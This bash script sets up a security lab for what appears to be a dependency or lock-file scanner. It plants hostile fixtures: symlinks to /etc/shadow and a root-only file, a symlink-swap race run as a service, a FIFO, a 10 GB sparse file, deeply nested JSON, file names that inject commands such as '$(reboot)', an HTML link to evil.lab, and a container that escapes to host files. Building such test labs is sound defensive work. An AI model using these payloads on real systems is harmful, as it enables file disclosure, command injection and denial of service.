#!/bin/bash
# Plants the hostile files of attacks 4 to 8 (HUJUM.md) in the lab, as the
# ordinary user "stranger". Run as root, after lab/setup.sh.
set -euo pipefail
[ "$(id -u)" = 0 ] || { echo "run as root" >&2; exit 1; }
case $(hostname) in serverqalqon-lab*) ;; *) echo "not the lab machine" >&2; exit 1 ;; esac

id stranger >/dev/null 2>&1 || useradd -m -s /bin/bash stranger
chmod 0755 /home/stranger
echo "LAB-ROOT-ONLY-MARKER=1.0" >/root/secret-marker
chmod 0600 /root/secret-marker

sudo -u stranger bash -s <<'S'
set -eu
cd ~
# 4: lock files that are links to files of root
mkdir -p link-shadow link-marker
echo '{"dependencies":{"a":"1"}}' | tee link-shadow/package.json >link-marker/package.json
ln -sfn /etc/shadow link-shadow/package-lock.json
ln -sfn /root/secret-marker link-marker/requirements.txt
# 7: a FIFO, an empty file of 10 GB, JSON 200 000 levels deep
mkdir -p fifo sparse deep
echo '{}' | tee fifo/package.json sparse/package.json >deep/package.json
[ -p fifo/package-lock.json ] || mkfifo fifo/package-lock.json
truncate -s 10G sparse/package-lock.json
python3 -c 'n=200000; print("{\"packages\":" + "["*n + "]"*n + "}")' >deep/package-lock.json
# 8: names that want to be commands, links or new lines. Each has a real hole.
python3 - <<'P'
import json, os
lock = {"lockfileVersion": 3, "packages": {"": {}, "node_modules/lodash": {"version": "4.17.15"},
        "node_modules/$(reboot)": {"version": "1.0.0"}, "node_modules/<a href='http://evil.lab'>x</a>": {"version": "1.0.0"}}}
for name in ("$(reboot)", "`reboot`", "<a href='http:evil.lab'>click<", "two\nlines; reboot", "-rf", "quote'\";reboot;'"):
    folder = os.path.join(os.path.expanduser("~/names"), name)
    os.makedirs(folder, exist_ok=True)
    json.dump({"dependencies": {"lodash": "4.17.15"}}, open(folder + "/package.json", "w"))
    json.dump(lock, open(folder + "/package-lock.json", "w"))
P
S

# 5: a program that swaps a good lock file and a link to root's file all the time
cat >/home/stranger/swap.py <<'P'
import json, os
os.makedirs("/home/stranger/swap", exist_ok=True)
os.chdir("/home/stranger/swap")
open("package.json", "w").write("{}")
good = json.dumps({"lockfileVersion": 3, "packages": {"node_modules/lodash": {"version": "4.17.15"}}})
while True:
    open("new", "w").write(good)
    os.rename("new", "package-lock.json")
    os.symlink("/root/secret-marker", "new")
    os.rename("new", "package-lock.json")
P
printf '[Service]\nUser=stranger\nExecStart=/usr/bin/python3 /home/stranger/swap.py\nCPUQuota=50%%\n' >/etc/systemd/system/lab-swap.service
systemctl daemon-reload
systemctl restart lab-swap

# 6: a container whose lock file is a link to a file of the host, in both directions
docker rm -f lab-escape >/dev/null 2>&1 || true
docker run -d --restart=always --name lab-escape -w /app node:22-alpine sh -c '
echo "{}" >package.json
ln -sfn /etc/shadow package-lock.json
ln -sfn ../../../../../../../../root/secret-marker requirements.txt
ln -sfn /proc/1/root/root/secret-marker yarn.lock
exec node -e "setInterval(()=>{},1e6)"' >/dev/null
echo "Planted. Go on with lab/HUJUM.md."
